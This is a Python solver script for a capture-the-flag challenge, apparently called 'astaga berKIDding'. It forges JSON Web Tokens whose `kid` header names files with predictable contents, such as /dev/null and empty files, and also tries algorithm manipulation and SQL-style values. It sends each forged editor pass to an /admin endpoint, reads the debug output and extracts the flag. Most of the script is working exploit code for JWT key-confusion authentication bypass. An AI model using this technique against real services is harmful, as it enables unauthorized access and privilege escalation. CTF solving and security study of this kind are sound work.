#!/usr/bin/env python3
"""
Debug-message prober for "astaga berKIDding".

The Editor's Desk answers a rejected pass with a debug panel: the `kid` it
looked up and what the verifier made of it. This script sends one probe per
scenario and prints exactly what comes back, so the guards can be read from the
outside without touching the source:

  * a null, non-string, or empty `kid`;
  * a value that is not a key file -- which reports the directory it searched;
  * non-regular files (/dev/null, pipes) and empty regular files;
  * algorithm manipulation;
  * the payload that is actually accepted, because its contents are predictable.

Nothing here reads a key file: the point of the challenge is that you never
need to. `kid` only has to name a file whose bytes you can predict, so that the
server signs with a secret you already know.

The scenario list is shared with `tokens.py`, which prints the same passes for
testing by hand.

    python3 solver/tester.py
    python3 solver/tester.py --url http://target:5000
    python3 solver/tester.py --only sql
"""

from __future__ import annotations

import argparse
import sys

from jwtkit import (
    BOLD,
    DEFAULT_HOSTNAME,
    DIM,
    EDITOR_CLAIMS,
    GREEN,
    READER_CLAIMS,
    RED,
    RESET,
    body_json,
    decode_token,
    extract_flag,
    http,
    kid_repr,
    reader_pass,
    scenarios,
    token_for,
)


def main() -> int:
    parser = argparse.ArgumentParser(description="probe the Editor's Desk debug panel")
    parser.add_argument("--url", default="http://localhost:5000", help="target base URL")
    parser.add_argument("--name", default="reader", help="name for the register")
    parser.add_argument("--hostname", default=DEFAULT_HOSTNAME, help="container hostname")
    parser.add_argument("--only", help="only run scenarios whose label contains this text")
    parser.add_argument(
        "--claims",
        choices=("editor", "reader"),
        default="editor",
        help="role to put in the forged pass (default: editor)",
    )
    args = parser.parse_args()

    base = args.url.rstrip("/")
    claims = EDITOR_CLAIMS if args.claims == "editor" else READER_CLAIMS

    print(f"{BOLD}target:{RESET} {base}")

    # The panel shows the same thing for any pass, so the probe only needs a
    # token shape; a reader pass is enough to hold one, and the forged ones below
    # carry whatever `kid` we want to ask about.
    status, token, text = reader_pass(base, args.name)
    if status != 200 or not token:
        print(f"{RED}could not claim a reader pass (HTTP {status}): {text.strip()}{RESET}")
        return 1
    header, payload = decode_token(token)
    print(f"{DIM}baseline pass: role={payload.get('role')} kid={header.get('kid')}{RESET}")
    print(
        f"{DIM}probe: GET /admin with a pass whose header carries each `kid` below, "
        f"claiming role={claims['role']}{RESET}\n"
    )

    rows = []
    accepted = []
    for scenario in scenarios(args.hostname):
        if args.only and args.only.lower() not in scenario["label"].lower():
            continue

        status, text = http(f"{base}/admin", token=token_for(scenario, claims))
        debug = body_json(text).get("debug", {})
        result = debug.get("reason") or body_json(text).get("error") or ""
        flag = extract_flag(text) if status == 200 else ""

        rows.append((scenario["label"], kid_repr(scenario["kid"]), status, result, flag))
        if status == 200:
            accepted.append(scenario["label"])

    width = max((len(row[0]) for row in rows), default=10)
    kid_width = max((len(row[1]) for row in rows), default=8)
    print(f"  {'probe'.ljust(width)}  {'kid'.ljust(kid_width)}  {'http':<4}  result")
    print(f"  {'-' * width}  {'-' * kid_width}  {'-' * 4}  {'-' * 52}")
    for label, shown, status, result, _ in rows:
        mark = GREEN if status == 200 else ""
        reset = RESET if status == 200 else ""
        print(f"  {label.ljust(width)}  {shown.ljust(kid_width)}  {mark}{status:<4}{reset}  {result}")

    for label, _, status, _, flag in rows:
        if status == 200 and flag:
            print(f"\n{GREEN}{BOLD}[+] {label} -> {flag}{RESET}")

    print(f"\n{BOLD}read this:{RESET}")
    print("  * a value that is not a key file reports the directory it searched,")
    print("    which is how you learn where keys live and how `kid` is used;")
    print("  * the accepted probes are accepted because the file they name has")
    print("    fixed, public contents -- no key material is read or leaked:")
    print("    the forged pass is signed with a secret you already know.")

    if accepted:
        print(f"\n{GREEN}{len(accepted)} payload(s) accepted: {', '.join(accepted)}{RESET}")
        return 0
    print(f"\n{RED}nothing was accepted{RESET}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
